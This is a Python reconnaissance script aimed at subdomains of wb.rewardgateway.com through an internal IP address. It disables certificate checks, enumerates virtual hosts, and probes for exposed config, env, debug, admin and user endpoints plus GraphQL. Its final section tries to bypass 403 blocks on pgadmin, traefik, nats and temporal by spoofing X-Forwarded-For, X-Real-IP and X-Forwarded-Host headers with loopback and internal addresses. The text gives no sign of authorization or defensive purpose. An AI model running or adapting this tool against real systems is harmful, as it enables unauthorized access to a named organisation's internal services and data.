import socket, ssl, re, json, time, hashlib
from concurrent.futures import ThreadPoolExecutor

IP = '10.32.11.93'
HOSTS = ['admin', 'console', 'manage', 'app', 'live', 'partner', 'snapshot-api', 'snapshot', 'sync', 'whoami',
         'temporal', 'nats', 'pgadmin', 'traefik', 'thumbor']
HOSTS = [h + '.wb.rewardgateway.com' for h in HOSTS]

def dns(name):
    try:
        return ','.join(sorted({a[4][0] for a in socket.getaddrinfo(name, 443)}))
    except Exception as e:
        return 'ERR'

def req(host, path='/', method='GET', body=None, hdrs=None, ip=IP, timeout=5.0, maxb=8000):
    try:
        ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
        raw = socket.create_connection((ip, 443), timeout); raw.settimeout(timeout)
        s = ctx.wrap_socket(raw, server_hostname=host)
        h = {'Host': host, 'User-Agent': 'Mozilla/5.0', 'Accept': '*/*', 'Connection': 'close'}
        if body is not None:
            h['Content-Type'] = 'application/json'
            h['Content-Length'] = str(len(body))
        if hdrs: h.update(hdrs)
        b = ''
        if body is not None: b = body
        lines = ['%s %s HTTP/1.0' % (method, path)] + ['%s: %s' % (k, v) for k, v in h.items()]
        s.sendall(('\r\n'.join(lines) + '\r\n\r\n').encode() + (b.encode() if b else b''))
        d = b''
        while len(d) < maxb:
            try: c = s.recv(8192)
            except socket.timeout: break
            if not c: break
            d += c
        s.close()
        return d
    except Exception as e:
        return ('ERR %r' % (e,)).encode()

def parse(b, bodycap=600):
    if b.startswith(b'ERR'): return 'ERR ' + b.decode('utf8','replace')[:120]
    hdr, _, body = b.partition(b'\r\n\r\n')
    first = hdr.split(b'\r\n', 1)[0].decode('latin1', 'replace').strip()
    m = re.match(r'HTTP/\S+\s+(\d+)', first)
    st = m.group(1) if m else '?'
    heads = {}
    for ln in hdr.split(b'\r\n')[1:]:
        if b':' in ln:
            k, v = ln.split(b':', 1)
            heads[k.decode('latin1').lower().strip()] = v.decode('latin1', 'replace').strip()
    txt = body[:bodycap].decode('utf8', 'replace')
    txt = re.sub(r'\s+', ' ', txt)
    return '%s ct=%s srv=%s loc=%s len=%d :: %s' % (st, heads.get('content-type', '')[:40], heads.get('server', '')[:30],
                                                    heads.get('location', '')[:80], len(body), txt[:bodycap])

def main():
    t0 = time.time()
    print('== DNS of wb hosts (VPC resolver) ==')
    for h in HOSTS + ['thumbor.wb.rewardgateway.com', 'auth.wb.rewardgateway.com', 'assets.wb.rewardgateway.com',
                      'link.wb.rewardgateway.com', 'static.wb.rewardgateway.com', 'sftp.wb.rewardgateway.com']:
        print('DNS', h, dns(h))

    print('== vhost probes ==')
    for h in HOSTS:
        r_root = parse(req(h, '/'), 500)
        print('ROOT', h, r_root)
        r_cfg = parse(req(h, '/api/config'), 1600)
        print('CFG ', h, r_cfg)
        r_hl = parse(req(h, '/api/health'), 100)
        print('HLTH', h, r_hl)
        r_gq = parse(req(h, '/graphql', method='POST', body='{"query":"query{__typename}"}'), 400)
        print('GQLP', h, r_gq)
        print('---')
    print('== extra paths on core hosts ==')
    PATHS = ['/api/version', '/api/status', '/api/docs', '/api/swagger', '/api/openapi.json', '/api/login',
             '/api/auth', '/api/auth/config', '/api/user', '/api/users', '/api/admin', '/api/admin/status',
             '/api/v1/config', '/api/internal/config', '/api/debug', '/api/env', '/api/info',
             '/api/clients', '/api/schemes', '/api/members', '/api/stats', '/api/metrics', '/api/v2/config']
    for h in ['admin.wb.rewardgateway.com', 'console.wb.rewardgateway.com', 'manage.wb.rewardgateway.com',
              'app.wb.rewardgateway.com', 'live.wb.rewardgateway.com', 'sync.wb.rewardgateway.com',
              'partner.wb.rewardgateway.com', 'snapshot-api.wb.rewardgateway.com']:
        outs = []
        for p in PATHS:
            r = parse(req(h, p), 200)
            if not r.startswith('404') and not r.startswith('ERR'):
                outs.append('%s => %s' % (p, r[:220]))
        print('EXTRA', h, ' ;; '.join(outs)[:1500] or '(all404)')
    print('== 403 hosts header bypass tries ==')
    for h in ['temporal.wb.rewardgateway.com', 'nats.wb.rewardgateway.com', 'pgadmin.wb.rewardgateway.com',
              'traefik.wb.rewardgateway.com', 'whoami.wb.rewardgateway.com']:
        outs = []
        for hn, hv in [('X-Forwarded-For', '127.0.0.1'), ('X-Forwarded-For', '10.0.101.49'),
                       ('X-Real-IP', '127.0.0.1'), ('X-Forwarded-For', '10.32.250.179'),
                       ('X-Forwarded-Host', 'localhost'), ('X-Forwarded-Proto', 'https')]:
            r = parse(req(h, '/', hdrs={hn: hv}), 150)
            outs.append('%s=%s => %s' % (hn, hv, r[:120]))
        # no host (IP) with this SNI
        r = parse(req(h, '/', hdrs={'Host': IP}), 150)
        outs.append('Host=IP => %s' % r[:120])
        print('BYP', h, ' ;; '.join(outs)[:1500])
    print('DONE %.1f' % (time.time()-t0))

main()
